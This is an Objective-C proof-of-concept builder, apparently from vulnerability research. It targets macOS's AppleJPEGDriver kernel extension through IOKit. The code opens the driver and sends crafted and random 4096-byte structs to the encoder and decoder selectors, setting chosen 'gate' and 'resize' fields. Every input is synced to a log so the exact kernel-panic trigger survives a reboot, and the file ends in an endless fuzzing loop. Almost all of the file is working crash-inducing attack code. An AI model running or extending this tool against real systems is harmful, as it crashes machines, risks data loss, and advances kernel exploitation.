/*
 * v047_deterministic.m — V-047 deterministic PoC builder
 *
 * Strategy: systematically probe sel 4 (startDecoderExt) and sel 5
 * (startEncoderExt) with controlled 4096-byte structs to find the
 * minimum input that reliably crashes.
 *
 * Phase 1: Test if initialization selectors (0/2) are needed first
 * Phase 2: Test struct with all zeros except key fields
 * Phase 3: Binary search on struct fields to find minimum crash input
 *
 * Each attempt is logged with F_FULLFSYNC before the IOKit call.
 * After panic reboot, last line = crash trigger with exact bytes.
 *
 * Build: clang -framework Foundation -framework IOKit -O2 -fobjc-arc \
 *        -o v047_deterministic v047_deterministic.m
 */
#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>

static int logfd = -1;

static void log_attempt(const char *phase, int sel, size_t sz,
                        const uint8_t *buf, const char *desc) {
    char line[512];
    int len = snprintf(line, sizeof(line), "phase=%s sel=%d sz=%zu desc=%s hex=",
                       phase, sel, sz, desc);
    int hexbytes = sz < 64 ? (int)sz : 64;
    for (int i = 0; i < hexbytes; i++)
        len += snprintf(line + len, sizeof(line) - len, "%02x", buf[i]);
    if (sz > 64)
        len += snprintf(line + len, sizeof(line) - len, "...(+%zu)", sz - 64);
    len += snprintf(line + len, sizeof(line) - len, "\n");
    write(logfd, line, len);
    fcntl(logfd, F_FULLFSYNC);
}

static kern_return_t try_struct(io_connect_t conn, int sel,
                                 void *in, size_t insz) {
    char out[4096] = {0};
    size_t outsz = sizeof(out);
    return IOConnectCallStructMethod(conn, sel, in, insz, out, &outsz);
}

int main() {
    printf("=== V-047 Deterministic PoC Builder ===\n");
    printf("Log: ~/v047-deterministic.log\n\n");

    io_service_t svc = IOServiceGetMatchingService(
        kIOMasterPortDefault, IOServiceMatching("AppleJPEGDriver"));
    if (!svc) { printf("AppleJPEGDriver not found\n"); return 1; }

    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) { printf("Open failed: 0x%x\n", kr); return 1; }
    printf("[+] Opened AppleJPEGDriver\n");

    logfd = open("/Users/dmaynor/v047-deterministic.log",
                 O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (logfd < 0) { perror("open log"); return 1; }

    uint8_t buf[4096];

    /*
     * Phase 1: Try sel 5 (startEncoderExt) with minimal structs
     * Test if the crash needs specific field values or if any
     * non-zero input works.
     */
    printf("[*] Phase 1: Minimal struct tests on sel 5 (startEncoderExt)\n");

    /* 1a: all zeros */
    memset(buf, 0, sizeof(buf));
    log_attempt("1a", 5, 4096, buf, "all_zeros");
    kr = try_struct(conn, 5, buf, 4096);
    printf("  1a all_zeros: 0x%x\n", kr);

    /* 1b: all 0xFF */
    memset(buf, 0xFF, sizeof(buf));
    log_attempt("1b", 5, 4096, buf, "all_ff");
    kr = try_struct(conn, 5, buf, 4096);
    printf("  1b all_ff: 0x%x\n", kr);

    /* 1c: all 0x41 */
    memset(buf, 0x41, sizeof(buf));
    log_attempt("1c", 5, 4096, buf, "all_41");
    kr = try_struct(conn, 5, buf, 4096);
    printf("  1c all_41: 0x%x\n", kr);

    /* 1d: init encoder first (sel 2), then try sel 5 with zeros */
    log_attempt("1d_init", 2, 0, buf, "init_encoder");
    kr = try_struct(conn, 2, NULL, 0);
    printf("  1d init_encoder(sel 2): 0x%x\n", kr);

    memset(buf, 0, sizeof(buf));
    log_attempt("1d", 5, 4096, buf, "post_init_zeros");
    kr = try_struct(conn, 5, buf, 4096);
    printf("  1d post_init_zeros: 0x%x\n", kr);

    /* 1e: init encoder, then sel 5 with all 0xFF */
    memset(buf, 0xFF, sizeof(buf));
    log_attempt("1e", 5, 4096, buf, "post_init_ff");
    kr = try_struct(conn, 5, buf, 4096);
    printf("  1e post_init_ff: 0x%x\n", kr);

    /* 1f: init encoder, then sel 5 with gate field (0x30) = 1 */
    memset(buf, 0, sizeof(buf));
    *(uint64_t *)(buf + 0x30) = 1;
    log_attempt("1f", 5, 4096, buf, "gate_0x30_eq_1");
    kr = try_struct(conn, 5, buf, 4096);
    printf("  1f gate_0x30=1: 0x%x\n", kr);

    /* 1g: gate + resize field (0x7C) = small value */
    memset(buf, 0, sizeof(buf));
    *(uint64_t *)(buf + 0x30) = 1;
    *(uint32_t *)(buf + 0x7C) = 0x100;
    log_attempt("1g", 5, 4096, buf, "gate_1_resize_0x100");
    kr = try_struct(conn, 5, buf, 4096);
    printf("  1g gate=1 resize=0x100: 0x%x\n", kr);

    /* 1h: gate + resize = larger */
    memset(buf, 0, sizeof(buf));
    *(uint64_t *)(buf + 0x30) = 1;
    *(uint32_t *)(buf + 0x7C) = 0x1000;
    log_attempt("1h", 5, 4096, buf, "gate_1_resize_0x1000");
    kr = try_struct(conn, 5, buf, 4096);
    printf("  1h gate=1 resize=0x1000: 0x%x\n", kr);

    /*
     * Phase 2: Same tests on sel 4 (startDecoderExt)
     */
    printf("\n[*] Phase 2: Minimal struct tests on sel 4 (startDecoderExt)\n");

    /* Re-init: close and reopen, init decoder (sel 0) */
    IOServiceClose(conn);
    svc = IOServiceGetMatchingService(
        kIOMasterPortDefault, IOServiceMatching("AppleJPEGDriver"));
    kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);

    log_attempt("2a_init", 0, 0, buf, "init_decoder");
    kr = try_struct(conn, 0, NULL, 0);
    printf("  2a init_decoder(sel 0): 0x%x\n", kr);

    /* 2b: sel 4 with gate=1 resize=0x100 */
    memset(buf, 0, sizeof(buf));
    *(uint64_t *)(buf + 0x30) = 1;
    *(uint32_t *)(buf + 0x7C) = 0x100;
    log_attempt("2b", 4, 4096, buf, "dec_gate_1_resize_0x100");
    kr = try_struct(conn, 4, buf, 4096);
    printf("  2b dec gate=1 resize=0x100: 0x%x\n", kr);

    /* 2c: sel 4 gate=1 resize=0x1000 */
    memset(buf, 0, sizeof(buf));
    *(uint64_t *)(buf + 0x30) = 1;
    *(uint32_t *)(buf + 0x7C) = 0x1000;
    log_attempt("2c", 4, 4096, buf, "dec_gate_1_resize_0x1000");
    kr = try_struct(conn, 4, buf, 4096);
    printf("  2c dec gate=1 resize=0x1000: 0x%x\n", kr);

    /* 2d: sel 4 all 0x41 */
    memset(buf, 0x41, sizeof(buf));
    log_attempt("2d", 4, 4096, buf, "dec_all_41");
    kr = try_struct(conn, 4, buf, 4096);
    printf("  2d dec all_41: 0x%x\n", kr);

    /*
     * Phase 3: Random probing with logging — if we survived this far,
     * the deterministic inputs above aren't crashing. Fall back to
     * random but log every attempt.
     */
    printf("\n[*] Phase 3: Random inputs with full logging\n");
    int attempt = 0;
    while (1) {
        /* Alternate sel 4 and 5 */
        for (int sel = 4; sel <= 5; sel++) {
            arc4random_buf(buf, sizeof(buf));
            char desc[32];
            snprintf(desc, sizeof(desc), "random_%d", attempt);
            log_attempt("3", sel, 4096, buf, desc);
            kr = try_struct(conn, sel, buf, 4096);
            printf("  phase3 attempt=%d sel=%d: 0x%x\n", attempt, sel, kr);
            attempt++;
        }
    }

    close(logfd);
    return 0;
}
